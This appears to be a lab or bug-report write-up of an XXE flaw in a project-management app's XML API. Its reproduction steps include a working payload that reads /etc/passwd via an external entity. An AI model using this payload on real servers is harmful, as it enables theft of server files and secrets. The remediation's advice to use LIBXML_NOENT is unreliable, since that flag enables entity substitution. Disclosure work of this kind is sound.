---
title: "XML External Entity (XXE) via Project Creation API — Pinnacle Project Manager"
date: 2026-11-15
slug: "auth-api"
categories: ["XML External Entity"]
author: "Bhagirath Saxena"
cover:
  image: "cover.png"
  relative: true
description: "XML External Entity (XXE) via Project Creation API — Pinnacle Project Manager Description Affected URL: https://auth-api.pwnedbox.site/index.php The Pinnacle Project Management application sends..."
summary: "XML External Entity (XXE) via Project Creation API — Pinnacle Project Manager Description Affected URL: https://auth-api.pwnedbox.site/index.php The Pinnacle Project Management application sends..."
ShowToc: true
TocOpen: false
---
XML External Entity (XXE) via Project Creation API — Pinnacle Project Manager

## Description
**Affected URL:** https://auth-api.pwnedbox.site/index.php

The Pinnacle Project Management application sends project creation data
as XML (Content-Type: application/xml) when a user submits the
"New Project" form. The server-side XML parser processes external
entity declarations without restriction, allowing an attacker to define
a DOCTYPE with an external entity referencing local files via the
file:// protocol.

The injected entity value is reflected in every field of the JSON
response, making this a Classic (in-band) XXE vulnerability. All XML
fields in the project structure — name, description, priority, and
assignee — are vulnerable to entity expansion.

## Steps to Reproduce
1. Log in to Pinnacle at https://auth-api.pwnedbox.site/ and click
   "+ New Project".
2. Fill in any values and click Create. Intercept the outgoing POST
   request to /index.php in Burp Suite.
   Normal request body:
   &lt;?xml version="1.0" encoding="UTF-8"?&gt;
   &lt;project&gt;
     &lt;name&gt;asdf&lt;/name&gt;
     &lt;description&gt;asdf&lt;/description&gt;
     &lt;priority&gt;Medium&lt;/priority&gt;
     &lt;assignee&gt;asdf&lt;/assignee&gt;
   &lt;/project&gt;
3. Send the intercepted request to Repeater.
4. Replace the body with the following XXE payload:
   &lt;?xml version="1.0" encoding="UTF-8"?&gt;
   &lt;!DOCTYPE foo [ &lt;!ENTITY payload SYSTEM "file:///etc/passwd"&gt; ]&gt;
   &lt;project&gt;
     &lt;name&gt;&payload;&lt;/name&gt;
     &lt;description&gt;&payload;&lt;/description&gt;
     &lt;priority&gt;&payload;&lt;/priority&gt;
     &lt;assignee&gt;&payload;&lt;/assignee&gt;
   &lt;/project&gt;
5. Send the request. The full contents of /etc/passwd are reflected
   in all four fields of the JSON response.

## POC (Proof of Concept)
![](poc1.png)
![](poc2.png)
![](poc3.png)

## Impact
An attacker with a valid session can read arbitrary local files from
the server by injecting external entity references into the XML project
creation body. The full /etc/passwd was retrieved and reflected in all
four response fields. This could be used to read application config
files, .env files, or other sensitive server-side files.

## Remediation
1. Disable external entity processing in the XML parser —
   use LIBXML_NOENT | LIBXML_NONET flags, or call
   libxml_disable_entity_loader(true) in PHP &lt; 8.0.
2. Disable DOCTYPE declarations entirely if not required.
3. Switch the project creation API to accept JSON instead of XML —
   eliminates the XXE attack surface completely.
